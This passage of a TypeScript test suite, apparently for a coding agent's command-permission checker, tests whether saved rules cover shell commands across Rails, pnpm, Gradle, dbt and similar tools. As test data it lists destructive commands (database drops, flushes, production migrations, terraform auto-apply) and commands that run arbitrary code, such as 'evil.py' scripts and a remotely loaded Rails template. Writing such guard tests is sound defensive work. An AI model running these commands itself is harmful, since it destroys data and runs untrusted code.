      ['bin/rails test:system --name test_rollback', 'bin/rails test:system'],
      ['bin/rails routes -g rollback', 'bin/rails routes'],
      ['bin/rails g model Shell', 'bin/rails g'],
      ['./gradlew build -x wipe', './gradlew build'],
      ['./gradlew build --exclude-task liquibaseRollback', './gradlew build'],
      ['composer show', 'composer show'],
      ['mix deps.tree', 'mix deps.tree'],
      ['gradle :api:test', 'gradle :api:test'],
      ['./gradlew assembleRelease testReleaseUnitTest', './gradlew assembleRelease'],
      ['./gradlew :app:bundleFreeRelease lintVitalRelease', './gradlew :app:bundleFreeRelease'],
      ['./gradlew test --tests com.example.DeployTest', './gradlew test'],
      ['turbo test --filter=@org/deploy', 'turbo test'],
      ['turbo test --filter @org/deploy', 'turbo test'],
      ['turbo test -F push-api', 'turbo test'],
      ['nx run-many -t test -p push-api', 'nx run-many'],
      ['nx test release-notes', 'nx test'],
      ['npx nx test release-notes', 'npx nx'],
      ['mvn test -pl push-api', 'mvn test'],
      ['turbo test -- src/deploy.test.ts', 'turbo test'],
      ['docker compose down', 'docker compose down'],
      ['gh release view 1.2', 'gh release view'],
      ['./scripts/create-x.sh', './scripts/create-x.sh'],
      ['./release/build.sh', './release/build.sh'],
      ['bun run deploy/test.ts', 'bun run deploy/test.ts'],
      ['yarn workspace @org/deploy test', 'yarn workspace @org/deploy test'],
      ['rails test test/models/release_test.rb:12', 'rails test'],
      ['yarn test deploy', 'yarn test'],
      ['cargo test truncate', 'cargo test'],
      ['yarn test purge', 'yarn test'],
      ['turbo test --filter truncate', 'turbo test'],
    ] as const)
      expect(missing(line, rule), line).toEqual([])
  })
  it('has none for a tool that runs whatever code it is given', () => {
    for (const command of [
      ...["runner 'User.delete_all'", 'r x.rb', 'console', 'c', 'dbconsole', 'db', 'new x -m tmp/a.rb', 'plugin new x'],
      // Rails hands these to rake.
      ...['app:template LOCATION=https://example.com/a.rb', "-e 'puts 1'", "db:migrate -e 'puts 1'", '-f tmp/a.rake'],
    ])
      for (const tool of ['rails', 'bin/rails', 'bundle exec rails', 'bundle exec bin/rails'])
        expect(missing(`${tool} ${command}`, tool), `${tool} ${command}`).toBeNull()
    for (const [rule, args] of [
      ...([
        ['bin/rails test', 'test/runner_test.rb'],
        ['bin/rails test', '-f'],
        ['bin/rails test:system', '-e test'],
      ] as const),
      ...([
        ['bin/rails routes', '-c users'],
        ['bin/rails routes', '-g users'],
      ] as const),
      ...([
        ['bin/rails db:migrate', '--trace'],
        ['bin/rails', '-T'],
      ] as const),
    ])
      expect(missing(`${rule} ${args}`, rule), `${rule} ${args}`).toEqual([])
  })
  it('judges what a runner starts as if it stood there by itself', () => {
    for (const [line, rule] of [
      ['bundle exec rake db:drop', 'bundle exec rake'],
      ['bundle exec rake test -r./docs/e.rb', 'bundle exec rake'],
      ['bundle exec rails db:drop', 'bundle exec rails'],
      ['bundle exec bin/rails db:drop', 'bundle exec bin/rails'],
      ['npx turbo deploy', 'npx turbo'],
      ['npx turbo@2 --filter=web deploy', 'npx turbo@2'],
      ['npm exec nx deploy', 'npm exec nx'],
      ['pnpm exec turbo deploy', 'pnpm exec turbo'],
      ['pnpm turbo deploy', 'pnpm turbo'],
      ['yarn nx deploy', 'yarn nx'],
      ['yarn workspace web turbo deploy', 'yarn workspace web turbo'],
      ['bunx turbo deploy', 'bunx turbo'],
      ['bun x turbo deploy', 'bun x turbo'],
      ['uv run make -f docs/evil.mk', 'uv run make'],
      ['uv run git push', 'uv run git'],
      ['uv run git -c core.pager=x log', 'uv run git'],
      ['uv tool run python x', 'uv tool run'],
      ['dotnet tool run x', 'dotnet tool run'],
      ['poetry run make deploy', 'poetry run make'],
      ['poetry run docker run x', 'poetry run docker'],
      ['composer exec make deploy', 'composer exec make'],
      ['npx cdk deploy', 'npx cdk'],
      ['npx prisma migrate reset', 'npx prisma'],
      ['pnpm exec wrangler pages deploy', 'pnpm exec wrangler'],
      ['npx sequelize-cli db:drop', 'npx sequelize-cli'],
      ['npx gulp deploy:prod', 'npx gulp'],
      ['uv run manage.py reset_db', 'uv run manage.py'],
      ['npx hardhat run scripts/deploy.ts', 'npx hardhat'],
      ['cd src && uv run scripts/x.py', 'uv run scripts/x.py'],
    ] as const)
      expect(missing(line, rule), line).toBeNull()
    expect(missingRules('uv run git status', ['uv run git'], '/repo', null)).toBeNull()
  })
  it('has none for a tool of a cloud, as its rule would name the service but not what is done to it', () => {
    for (const line of [
      ...['uv run aws s3 ls', 'uvx awscli s3 ls', 'uvx awscli@1 s3 ls', 'npx aws s3 ls', 'pnpm exec aws s3 ls'],
      ...['pnpm aws s3 ls', 'yarn workspace web aws s3 ls', 'bundle exec aws s3 ls', 'uv run ./aws s3 ls'],
      ...['.venv/bin/aws s3 ls', 'python .venv/bin/aws s3 ls', 'uv run az vm list', '.venv/bin/az vm list'],
      ...['uv run gcloud compute instances list', 'uv run aws ec2 terminate-instances --instance-ids i-1'],
    ])
      expect(missing(line), line).toBeNull()
    // One from before.
    expect(missing('uv run aws s3 cp x s3://b/x', 'uv run aws s3')).toBeNull()
    expect(isStillRule('uv run aws s3', '/repo')).toBe(false)
    expect(isFinal('uv run aws s3 *')).toBe(true)
    // With these the verb is in the rule.
    for (const [line, rule] of [
      ['uv run terraform plan', 'uv run terraform plan'],
      ['uv run kubectl get pods', 'uv run kubectl get'],
      ['npx wrangler dev', 'npx wrangler dev'],
      ['npx aws-cdk diff', 'npx aws-cdk diff'],
      ['node_modules/.bin/wrangler dev', 'node_modules/.bin/wrangler dev'],
    ] as const)
      expect(missing(line), line).toEqual([rule])
  })
  it('goes on allowing the rest of what a runner starts', () => {
    for (const [line, rule] of [
      ['bundle exec rake', 'bundle exec rake'],
      ['bundle exec rake test', 'bundle exec rake test'],
      ['bundle exec rake -T', 'bundle exec rake'],
      ['bundle exec rails test', 'bundle exec rails test'],
      ['npx turbo --filter=web test', 'npx turbo'],
      ['npx cdk diff', 'npx cdk diff'],
      ['npx sequelize-cli db:migrate', 'npx sequelize-cli db:migrate'],
      ['npx mocha test/deploy.test.js src/release/a.js --push-state', 'npx mocha'],
      ['uv run nose2 tests/test_deploy.py', 'uv run nose2'],
      ['npx vitest run deploy', 'npx vitest'],
      ['uv run git status', 'uv run git'],
      ['uv run make', 'uv run make'],
      ['uv run make test -j8', 'uv run make test'],
      ['npm run make -- --arch arm64', 'npm run make'],
      ['yarn make --arch arm64', 'yarn make'],
      ['npm run docker', 'npm run docker'],
      ['uv run scripts/x.py', 'uv run scripts/x.py'],
      ['cd packages/a && npx @biomejs/biome check', 'npx @biomejs/biome'],
    ] as const)
      expect(missing(line, rule), line).toEqual([])
  })
  it('asks when what npm and the like start is given something grave, be it a program or a script', () => {
    for (const [rule, args] of [
      ['pnpm cdk', 'deploy --all'],
      ['pnpm cdk', 'destroy --force'],
      ['pnpm cdk', '--app x deploy'],
      ['pnpm prisma', 'migrate reset'],
      ['pnpm prisma', 'db push --force-reset'],
      ['pnpm prisma', 'db seed --reset'],
      ['yarn prisma', 'migrate reset'],
      ['bun prisma', 'migrate reset'],
      ['bun seed.ts', '--reset'],
      ['pnpm wrangler', 'delete'],
      ['pnpm drizzle-kit', 'drop'],
      ['pnpm changeset', 'publish'],
      ['yarn workspace web cdk', 'deploy'],
      ['yarn workspaces run cdk', 'deploy'],
      ['npm run cdk', 'deploy'],
      ['npm run cdk', '-- deploy'],
      ['npm run-script db', '-- --drop'],
      ['npm run info', '-- --wipe'],
      ['npm start', '-- --reset-db'],
    ] as const) {
      expect(missing(rule, rule), rule).toEqual([])
      expect(missing(`${rule} ${args}`, rule), `${rule} ${args}`).toBeNull()
    }
    for (const [rule, args] of [
      ['pnpm cdk', 'synth --all'],
      ['pnpm cdk', 'diff'],
      ['pnpm prisma', 'generate'],
      ['pnpm prisma', 'migrate dev --name add_users'],
      ['pnpm wrangler', 'dev --port 80'],
      ['pnpm changeset', 'status'],
      ['pnpm storybook', 'build'],
      ['pnpm build', 'web'],
      ['pnpm build', 'api --release'],
      ['pnpm build', '--filter deploy'],
      ['pnpm vite', 'build --force'],
      ['pnpm lint', 'api'],
      ['pnpm lint', 'deploy --fix'],
      ['pnpm e2e', 'login'],
      ['pnpm why', 'release-it'],
      ['pnpm jest', '--resetMocks deploy'],
      ['yarn test:unit', 'reset'],
      ['yarn workspace web test', 'deploy'],
      ['yarn workspaces run test', 'deploy'],
      ['bun test', 'reset'],
      ['npm t', 'login'],
      ['npm test', '-- --resetMocks deploy'],
      ['npm run dev', '-- --port 80 --reset-cache'],
      ['npm run build', '-- --release src/deploy.ts'],
      ['npm view', 'release'],
    ] as const)
      expect(missing(`${rule} ${args}`, rule), `${rule} ${args}`).toEqual([])
  })
  it('takes what follows -w or --workspace of npm for the name of a package', () => {
    for (const [line, rule] of [
      ['npm run build -w push-service', 'npm run build'],
      ['npm run build --workspace push-service', 'npm run build'],
      ['npm run dev --silent -w release-notes -w web -- --port 80', 'npm run dev'],
      ['npm start -w push-service', 'npm start'],
    ] as const)
      expect(missing(line, rule), line).toEqual([])
    for (const line of [
      ...['npm run cdk -w web deploy', 'npm run cdk -w web -- deploy', 'npm run cdk -- -w deploy'],
      ...['npm run cdk -w -- -w deploy', 'npm run cdk -w -- deploy', 'npm run cdk -w web -- --workspace deploy'],
    ])
      expect(missing(line, 'npm run cdk'), line).toBeNull()
    // To pnpm it is the root and has no name.
    expect(missing('pnpm cdk -w deploy', 'pnpm cdk')).toBeNull()
  })
  it('names the packages that pnpm is to run a script of', () => {
    for (const [line, rule] of [
      ['pnpm --filter web test', 'pnpm --filter web test'],
      ['pnpm --filter=@org/web run build --watch', 'pnpm --filter=@org/web run build'],
      ['pnpm -F api test src/a.test.ts', 'pnpm -F api test'],
      ['pnpm -r test', 'pnpm -r test'],
      ['pnpm --recursive run lint', 'pnpm --recursive run lint'],
      ['pnpm --filter web --filter api test', 'pnpm --filter web --filter api test'],
      ['pnpm --filter deploy test', 'pnpm --filter deploy test'],
      ['pnpm --filter web vitest run', 'pnpm --filter web vitest'],
      ['pnpm --filter web cdk diff', 'pnpm --filter web cdk'],
      ['cd /repo && pnpm --filter web test 2>&1 | tail -3', 'pnpm --filter web test'],
    ] as const) {
      expect(missing(line), line).toEqual([rule])
      expect(missing(line, rule), line).toEqual([])
    }
    // After one of its own commands pnpm still takes more packages.
    for (const more of ['--filter api', '--filter=api', '-F api', '-filter api', '--filter-prod api', '-w', '-rw'])
      expect(missing(`pnpm --filter web test ${more}`, 'pnpm --filter web test'), more).toBeNull()
    for (const line of ['pnpm -r test --workspace-root', 'pnpm -r test --include-workspace-root'])
      expect(missing(line, 'pnpm -r test'), line).toBeNull()
    for (const [line, rule] of [
      ['pnpm --filter web test -- --filter api', 'pnpm --filter web test'],
      ['pnpm --filter web test --silent', 'pnpm --filter web test'],
      ['pnpm --filter web run build --filter api -w', 'pnpm --filter web run build'],
      ['pnpm --filter web tsc -w', 'pnpm --filter web tsc'],
      ['pnpm --filter web lint --fix', 'pnpm --filter web lint'],
    ] as const)
      expect(missing(line, rule), line).toEqual([])
    // Each is about its own packages.
    expect(missing('pnpm --filter web test', 'pnpm -r test', 'pnpm test', 'pnpm --filter api test')).toHaveLength(1)
    expect(missing('pnpm test', 'pnpm --filter web test')).toEqual(['pnpm test'])
  })
  it('asks when more packages come after pnpm’s own test', () => {
    for (const test of ['pnpm test', 'pnpm t', 'pnpm tst'])
      for (const more of [
        ...['--filter api', '--filter=api', '-F api', '-filter api', '--filter-prod api', 'src/a.test.ts --filter api'],
        ...['-r', '-sr', '--recursive', '--rec', '-w', '--workspace-root'],
      ])
        expect(missing(`${test} ${more}`, test), `${test} ${more}`).toBeNull()
    for (const [line, rule] of [
      ['pnpm test --run src/a.test.ts', 'pnpm test'],
      ['pnpm test --reporter=dot --watch -t basket', 'pnpm test'],
      ['pnpm test --record', 'pnpm test'],
      ['pnpm test -- --filter api -r', 'pnpm test'],
      // The script gets those.
      ['pnpm run test --filter api', 'pnpm run test'],
      ['pnpm build --filter api', 'pnpm build'],
      ['pnpm e2e -r', 'pnpm e2e'],
      // They only read.
      ['pnpm list --filter api', 'pnpm list'],
      ['pnpm why x -r', 'pnpm why'],
    ] as const)
      expect(missing(line, rule), line).toEqual([])
  })
  it('has none for packages that are not plainly named, nor for what is grave or runs anything in them', () => {
    for (const packages of ['--filter web', '--filter=web', '-F web', '-r', '--recursive', '-r --filter web'])
      for (const rest of [
        ...['', 'add x', 'install', 'up', 'publish', 'deploy out', 'cdk deploy', 'run cdk -- destroy', 'db --reset'],
        ...['exec node x', 'exec tsc', 'dlx x', 'x y', 'node a/b.js', 'python -m pytest', './run.sh', 'run a/b'],
        ...['git status', 'run git status', 'uv run git status', 'npm test', 'npx vitest', 'bash x'],
        ...['git@2 status', 'go run ./cmd/x', 'make test', 'gh pr view 1', 'docker compose up'],
        ...['-C ../x test', '--dir x test', 'test -C x', '--filter ../x test', 'vitest --config docs/x.ts'],
      ])
        for (const at of ['/repo', null])
          expect(missingRules(`pnpm ${packages} ${rest}`, [], '/repo', at), `${packages} ${rest}`).toBeNull()
    for (const line of [
      ...['pnpm --filter ../x test', 'pnpm --filter ./web test', 'pnpm --filter . test', 'pnpm --filter=..x test'],
      ...['pnpm --filter web... test', 'pnpm --filter ...web test', "pnpm --filter '!web' test"],
      ...["pnpm --filter '*' test", "pnpm --filter '{packages/a}' test", "pnpm --filter '[main]' test"],
      ...['pnpm --filter -r test', 'pnpm --filter= test', 'pnpm --filter "a b" test', 'pnpm -C web test'],
      ...['pnpm --filter /tmp/x test', 'yarn --filter web test', 'npm -r test', 'pnpm --filter web'],
    ])
      expect(missing(line), line).toBeNull()
  })
  it('names the task of a script or program that takes some', () => {
    for (const [line, rule] of [
      ['uv run dbt test --select orders', 'uv run dbt test'],
      ['uv run dbt run --target dev', 'uv run dbt run'],
      ['./manage.py test shop', './manage.py test'],
      ['python ./manage.py test', 'python ./manage.py test'],
      ['uv run manage.py migrate', 'uv run manage.py migrate'],
      ['scripts/db.sh status', 'scripts/db.sh status'],
      ['node scripts/x.mjs report --all', 'node scripts/x.mjs report'],
      ['bun run scripts/x.ts report', 'bun run scripts/x.ts report'],
      ['cargo sqlx prepare --check', 'cargo sqlx prepare'],
      ['cargo nextest run a_test', 'cargo nextest run'],
      ['poetry self show', 'poetry self show'],
      ['npx prisma generate', 'npx prisma generate'],
      ['npx prisma migrate dev', 'npx prisma migrate'],
      ['uv run coverage report', 'uv run coverage report'],
      ['./vendor/bin/sail up', './vendor/bin/sail up'],
      ['./vendor/bin/sail npm run build', './vendor/bin/sail npm run build'],
      ['./vendor/bin/sail phpunit tests/a.php', './vendor/bin/sail phpunit'],
      ['bin/bundle exec rspec', 'bin/bundle exec rspec'],
    ] as const) {
      expect(missing(line), line).toEqual([rule])
      // What was saved before tasks were part of a rule.
      expect(missingRules(line, [rule.split(' ').slice(0, -1).join(' ')], '/repo'), line).toEqual([rule])
    }
  })
  it('names the task of make, Gradle, Maven, rake and Rails, also by their path or after a runner', () => {
    for (const [test, other] of [
      ['./gradlew test', 'flywayClean'],
      ['./mvnw test', 'flyway:clean'],
      ['tools/make test', 'migrate'],
      ['bin/rake spec', 'db:migrate'],
      ['bundle exec rake spec', 'db:migrate'],
      ['bundle exec rails test', 'db:rollback'],
      ['bundle exec bin/rails test', 'db:rollback'],
      ['bin/rails test', 'db:migrate'],
      ['uv run make test', 'migrate'],
      ['uv run ./gradlew test', 'flywayClean'],
      ['poetry run just test', 'migrate'],
      ['composer exec make test', 'migrate'],
      ['npm exec make test', 'migrate'],
      ['pnpm exec make test', 'migrate'],
      ['npx just test', 'migrate'],
    ] as const) {
      const start = test.split(' ').slice(0, -1).join(' ')
      expect(missing(test), test).toEqual([test])
      expect(missing(`${test} --verbose`, test), test).toEqual([])
      // Neither the yes to another task nor what was saved before covers it.
      expect(missing(`${start} ${other}`, test, start), other).toEqual([`${start} ${other}`])
    }
    // What was saved before still covers a call without a task.
    for (const start of ['./gradlew', './mvnw', 'bin/rails', 'bundle exec rake', 'uv run make', 'npx just'])
      expect(missing(`${start} --version`, start), start).toEqual([])
    for (const line of ['bundle exec rake db:purge', 'bin/rails db:truncate_all', 'bin/rails destroy model X'])
      expect(missing(line, 'bin/rails', 'bundle exec rake'), line).toBeNull()
  })
  it('finds the task after options that only say how Gradle and Maven run', () => {
    for (const [line, rule] of [
      ['mvn -q test', 'mvn test'],
      ['mvn -B -ntp verify -DskipITs', 'mvn verify'],
      ['./mvnw -q -DskipTests package', './mvnw package'],
      ['gradle --quiet test', 'gradle test'],
      ['./gradlew --no-daemon --stacktrace test', './gradlew test'],
      ['./gradlew run --args=x', './gradlew run'],
    ] as const) {
      expect(missing(line), line).toEqual([rule])
      expect(missing(line, rule), line).toEqual([])
    }
    for (const [line, rule] of [
      ['mvn -q deploy', 'mvn test'],
      ['mvn -s docs/x.xml test', 'mvn test'],
      ['mvn -q -f docs/pom.xml test', 'mvn test'],
      ['mvn -q ../x test', 'mvn test'],
      ['./gradlew --init-script docs/x.gradle test', './gradlew'],
      ['./gradlew -p docs test', './gradlew'],
      ['./gradlew test --init-script ../x.gradle', './gradlew test'],
      ['make -B test', 'make test'],
      ['mvn -q', 'mvn'],
      ['make', 'make'],
      ['/tmp/gradlew test', '/tmp/gradlew test'],
    ] as const)
      expect(missingRules(line, [rule], '/repo'), line).toBeNull()
  })
  it('names what follows a task called run, exec and the like, as that may be what it runs', () => {
    for (const rule of [
      ...['just run web', 'just exec web', 'make compose up', 'gradle run web', './just run web'],
      ...['bundle exec rake run web', 'make run', 'just run', 'gradle run', './gradlew run', 'uv run just run web'],
    ])
      expect(missing(rule), rule).toEqual([rule])
    expect(missing('just run web --port 80', 'just run web')).toEqual([])
    expect(missing('just run worker', 'just run', 'just run web')).toEqual(['just run worker'])
    for (const line of [
      ...['just run node -e 1', 'just run python -c x', 'just run bash', 'just exec -- psql', 'just run -c x'],
      ...['just run drop-db', 'make run -j4 node', './just run node -e 1', 'bundle exec rake run node'],
    ])
      expect(missing(line, 'just run', 'just exec', 'make run', './just run', 'bundle exec rake run'), line).toBeNull()
    expect(missing('just exec psql -c x', 'just exec')).toEqual(['just exec psql'])
  })
  it('goes on allowing a script or program that is given a file, a number or options', () => {
    for (const [line, rule] of [
      ['uv run pytest tests/a.py', 'uv run pytest'],
      ['uv run pytest tests', 'uv run pytest'],
      ['./lint.sh src/a.ts', './lint.sh'],
      ['./lint.sh src/deploy.ts', './lint.sh'],
      ['./lint.sh --fix src', './lint.sh'],
      ['./bench.sh 100', './bench.sh'],
      ['./gradlew --version', './gradlew'],
      ['./node_modules/.bin/eslint src', './node_modules/.bin/eslint'],
      ['node scripts/x.mjs --target web', 'node scripts/x.mjs'],
      ['npx madge --circular src', 'npx madge'],
      ['uv run scripts/x.py --limit 5', 'uv run scripts/x.py'],
      ['uv run dbt --version', 'uv run dbt'],
      ['cargo test a_name', 'cargo test'],
      ['cargo clippy --all-targets', 'cargo clippy'],
    ] as const)
      expect(missing(line, rule), line).toEqual([])
  })
  it('asks for another task than the one that is allowed, and each time for a grave one', () => {
    for (const [line, rule] of [
      ['uv run dbt run --target dev', 'uv run dbt test'],
      ['./manage.py migrate', './manage.py test'],
      ['uv run manage.py loaddata x', 'uv run manage.py'],
    ] as const)
      expect(missing(line, rule), line).toHaveLength(1)
    for (const line of [
      'uv run dbt run --full-refresh --target prod',
      'uv run dbt run -xf',
      'uv run dbt run-operation wipe_all',
      'uv run dbt --debug run',
      './manage.py flush --no-input',
      './manage.py --settings x flush',
      './manage.py --settings x migrate',
      './manage.py shell',
      './manage.py shell_plus',
      './manage.py dbshell',
      'uv run alembic downgrade base',
      'uv run terraform apply -auto-approve',
      'uv run terraform plan --auto-approve',
      'uv run terraform state rm x',
      'uv run aws s3 rm x',
      'uv run coverage run evil.py',
      'uv run ipython x',
      'cargo sqlx database drop -y',
      'poetry self add evil',
      'poetry self sync',
      'uv self update',
      'poetry env remove --all',
      'dotnet ef database drop',
      'scripts/db.sh drop',
      'scripts/db.sh all drop',
      'npx prisma db execute --file x.sql',
      'npx knex migrate:rollback',
      'npx knex --env prod migrate:latest',
      './vendor/bin/sail artisan migrate:fresh',
      './vendor/bin/sail php evil.php',
      './vendor/bin/sail bash',
      './vendor/bin/sail tinker',
      './vendor/bin/sail composer require x/y',
      './vendor/bin/sail npm install x',
      'bin/bundle install',
      'bin/composer require x/y',
    ])
      for (const length of [1, 2, 3])
        expect(missingRules(line, [line.split(' ').slice(0, length).join(' ')], '/repo'), line).toBeNull()
  })
  it('names the task of a program that go, swift, mix or deno runs from the project', () => {
    for (const start of [
      'go run ./cmd/db',
      'go run ./cmd/make',
      'go run .',
      'swift run app',
      'mix run x.exs',
      'deno run x.ts',
    ]) {
      expect(missing(`${start} status`, start), start).toEqual([`${start} status`])
      expect(missing(start, start), start).toEqual([])
      expect(missing(`${start} --port 80 a.txt`, start), start).toEqual([])
      for (const task of ['drop', 'migrate down', 'upgrade'])
        expect(missing(`${start} ${task}`, start), `${start} ${task}`).toBeNull()
    }
  })
  it('allows a script with the name of a tool when it is given nothing', () => {
    for (const script of ['scripts/bundle', 'scripts/docker', './scripts/swift']) {
      expect(missing(script), script).toEqual([script])
      expect(isStillRule(script, '/repo'), script).toBe(true)
    }
    expect(missing('scripts/docker run x', 'scripts/docker')).toBeNull()
    // Those install.
    for (const line of ['bin/bundle', './vendor/bin/composer', 'node_modules/.bin/yarn'])
      expect(missing(line, line), line).toBeNull()
  })
  it('asks for a task after options, whatever shorter rule there is', () => {
    for (const [rule, args] of [
      ['uv run alembic', '-c alembic.ini upgrade head'],
      ['uv run alembic', '-x env=prod upgrade head'],
      ['uv run alembic', '--raiseerr upgrade'],
      ['./manage.py', '--settings=prod loaddata x'],
      ['./manage.py', '--settings=prod createsuperuser'],
      ['./manage.py', '-- loaddata'],
      ['uv run dbt', '--target prod retry'],
      ['npx typeorm', '-d x.ts schema:sync'],
      ['cargo +nightly', '--locked install evil'],
    ] as const)
      expect(missing(`${rule} ${args}`, rule), `${rule} ${args}`).toBeNull()
    for (const [rule, args] of [
      ['npx depcruise', '--config=.dependency-cruiser.js src'],
      ['npx madge', '--circular src lib'],
      ['./serve.sh', '--name web --port 80'],
    ] as const)
      expect(missing(`${rule} ${args}`, rule), `${rule} ${args}`).toEqual([])
  })
  it('asks for an option with the name of something grave, but not for its opposite or a release build', () => {
    for (const [rule, options] of [
      ['node scripts/seed.mjs', '--reset --env=production'],
      ['node scripts/seed.mjs', '--env=production --dropDb=true'],
      ['python scripts/import.py', '--delete-existing'],
      ['./scripts/db.sh', '--drop'],
      ['uv run tool', '--wipe'],
      ['node scripts/seed.mjs', '--wipeDb'],
      ['node scripts/seed.mjs', '--flushAll=true'],
      ['node scripts/seed.mjs', '--purge'],
      ['node scripts/seed.mjs', '--truncate'],
      ['node scripts/seed.mjs', '--eraseAll'],
      ['node scripts/seed.mjs', '--nuke'],
      ['node scripts/seed.mjs', 'wipeDb'],
      ['node scripts/seed.mjs', '--drop-db-and-cache'],
      ['node scripts/seed.mjs', '--push-cache'],
      ['uv run tool sync', '--apply'],
      // Go's programs take one dash too.
      ['go run ./cmd/x', '-wipe'],
      ['go run ./cmd/x', '--wipe'],
    ] as const) {
      expect(missing(rule, rule), rule).toEqual([])
      expect(missing(`${rule} ${options}`, rule), `${rule} ${options}`).toBeNull()
    }
    for (const [rule, options] of [
      ['node scripts/seed.mjs', '--no-reset --env=staging --verbose'],
      ['node scripts/seed.mjs', '--config=scripts/reset.json --only=drop'],
      ['./build.sh', '--release'],
      ['./build.sh', '-r -d -v --force'],
      ['cargo nextest run', '--release --no-fail-fast'],
      ['uv run pytest', '--no-reset'],
      ['uv run dbt run', '--select orders --threads 4'],
      ['./manage.py test', '--keepdb --parallel --noinput'],
      ['npx cypress run', '--headless --browser=chrome'],
      ['npx tsup', '--clean --watch --minify'],
      ['npx tsup', '--drop-console'],
      ['npx esbuild', '--bundle --drop:console --drop-labels=DEV'],
      ['npx react-native start', '--reset-cache'],
      ['npx react-native start', '--resetCache'],
      ['node scripts/seed.mjs', '--purge-cache --no-truncate'],
      ['pnpm build', '--purge-cache'],
      ['go run ./cmd/x', '-port=8080 --debug'],
    ] as const)
      expect(missing(`${rule} ${options}`, rule), `${rule} ${options}`).toEqual([])
  })
  it('asks each time for a task on production', () => {
    for (const [line, rule] of [
      ['uv run dbt run --target prod', 'uv run dbt run'],
      ['uv run dbt run --target=prod_eu', 'uv run dbt run'],
      ['uv run dbt run -t prod', 'uv run dbt run'],
      ['uv run dbt run -tprod', 'uv run dbt run'],
      ['uv run dbt run -xt=prod', 'uv run dbt run'],
      ['uv run dbt build --target prod', 'uv run dbt build'],
      ['uv run dbt test --target prod', 'uv run dbt test'],
      ['uv run dbt seed --target prod', 'uv run dbt seed'],
      ['php artisan migrate --env=production', 'php artisan migrate'],
      ['php artisan migrate --database=prod', 'php artisan migrate'],
      ['php artisan migrate --data prod', 'php artisan migrate'],
      ['php artisan migrate --force', 'php artisan migrate'],
      ['php artisan db:seed --force', 'php artisan db:seed'],
      ['./vendor/bin/sail artisan migrate --force', './vendor/bin/sail artisan migrate'],
      ['php artisan test --env=production', 'php artisan test'],
      ['./manage.py migrate --database=prod', './manage.py migrate'],
      ['go run ./cmd/migrate up --env prod', 'go run ./cmd/migrate up'],
      ['go run ./cmd/migrate up -env live', 'go run ./cmd/migrate up'],
      ['./gradlew flywayMigrate -Penv=prod', './gradlew flywayMigrate'],
      ['./gradlew flywayMigrate -Penvironment=Production', './gradlew flywayMigrate'],
      ['./gradlew build flywayMigrate -Penv=prod', './gradlew build'],
      ['./gradlew flywayMigrate -P env=prod', './gradlew flywayMigrate'],
      ['./gradlew flywayMigrate --project-prop env=prod', './gradlew flywayMigrate'],
      ['./gradlew flywayMigrate --project-prop=env=prod', './gradlew flywayMigrate'],
      ['just migrate env=prod', 'just migrate'],
      ['turbo run build migrate -- --env=production', 'turbo run build'],
      ['turbo build db:migrate --filter web -- --env=production', 'turbo build'],
      ['npm run migrate -- --env production', 'npm run migrate'],
      ['npx nx migrate-db --env=prod', 'npx nx'],
      ['node scripts/seed.mjs --env=production', 'node scripts/seed.mjs'],
      ['npx sst diff --stage prod', 'npx sst diff'],
      ['npx serverless invoke --stage=production', 'npx serverless invoke'],
      ['npx wrangler dev -e production', 'npx wrangler dev'],
      ['npx wrangler dev -e eu-prod', 'npx wrangler dev'],
      ['npx wrangler dev -e=prod_eu', 'npx wrangler dev'],
      ['npx wrangler dev -eProd', 'npx wrangler dev'],
      ['npm start -- -e awsProd', 'npm start'],
      ['dotnet run -e ASPNETCORE_ENVIRONMENT=Production', 'dotnet run'],
      ['npx newman run api.json -e envs/live.json', 'npx newman run'],
      ['./scripts/run.sh migrate -e=prod', './scripts/run.sh migrate'],
      ['./gradlew flywayMigrate -Denv=prod', './gradlew flywayMigrate'],
      ['mvn flyway:migrate -Dstage=prod', 'mvn flyway:migrate'],
      ['mvn flyway:migrate -Pprod', 'mvn flyway:migrate'],
      ['./mvnw flyway:migrate -P eu,prod', './mvnw flyway:migrate'],
      ['mvn flyway:migrate -Peu-prod', 'mvn flyway:migrate'],
      ['mvn flyway:migrate -P dev,+awsProd', 'mvn flyway:migrate'],
      ['mvn package flyway:migrate -Pprod', 'mvn package'],
      ['mvn package -T 1C flyway:migrate -Pprod', 'mvn package'],
      ['./scripts/run.sh migrate prod', './scripts/run.sh migrate'],
      ['./scripts/run.sh migrate -- live', './scripts/run.sh migrate'],
      ['node scripts/x.mjs migrate prod', 'node scripts/x.mjs migrate'],
      ['uv run manage.py migrate prod', 'uv run manage.py migrate'],
      ['go run ./cmd/db migrate prod', 'go run ./cmd/db migrate'],
      ['npm run migrate -- prod', 'npm run migrate'],
      ['npm run migrate -w api -- prod', 'npm run migrate'],
      ['npm run migrate --workspace=api -- prod', 'npm run migrate'],
      ['npm run migrate --workspace api prod', 'npm run migrate'],
      ['npm run migrate --workspaces -- prod', 'npm run migrate'],
      ['npm run migrate --silent -- prod', 'npm run migrate'],
      ['npm start production', 'npm start'],
      ['cargo run -- prod', 'cargo run'],
      ['cargo r -- prod', 'cargo r'],
      ['cargo run --release -- prod', 'cargo run'],
      ['cargo run --bin migrate -- prod', 'cargo run --bin migrate'],
      ['cargo run --bin migrate --release -- prod', 'cargo run --bin migrate'],
      ['deno task migrate prod', 'deno task migrate'],
      ['composer run migrate prod', 'composer run migrate'],
      ['composer run-script migrate -- prod', 'composer run-script migrate'],
      ['dotnet run migrate prod', 'dotnet run migrate'],
      ['pnpm migrate prod', 'pnpm migrate'],
      ['pnpm --filter api migrate prod', 'pnpm --filter api migrate'],
      ['yarn workspace api migrate prod', 'yarn workspace api migrate'],
      ['bun run migrate prod', 'bun run migrate'],
      ['make migrate prod', 'make migrate'],
      ['uv run make migrate prod', 'uv run make migrate'],
      ['just migrate prod', 'just migrate'],
      ['rake db:migrate prod', 'rake db:migrate'],
      ['./gradlew -q flywayMigrate prod', './gradlew flywayMigrate'],
      ['cargo sqlx migrate revert', 'cargo sqlx migrate'],
      ['npx typeorm migration:revert', 'npx typeorm'],
    ] as const)
      expect(missingRules(line, [rule], '/repo'), line).toBeNull()
    expect(isFinal('uv run dbt run --target prod *')).toBe(true)
    expect(isFinal('./manage.py migrate --database=prod *')).toBe(true)
    expect(isFinal('./scripts/run.sh migrate prod *')).toBe(true)
  })
  it('goes on allowing other targets, builds and tests with the settings of production', () => {
    for (const [line, rule] of [
      ['uv run dbt run --target dev', 'uv run dbt run'],
      ['uv run dbt run --select products --target dev', 'uv run dbt run'],
      ['uv run dbt run -t products', 'uv run dbt run'],
      ['php artisan migrate --env=testing', 'php artisan migrate'],
      ['npx webpack --env production', 'npx webpack'],
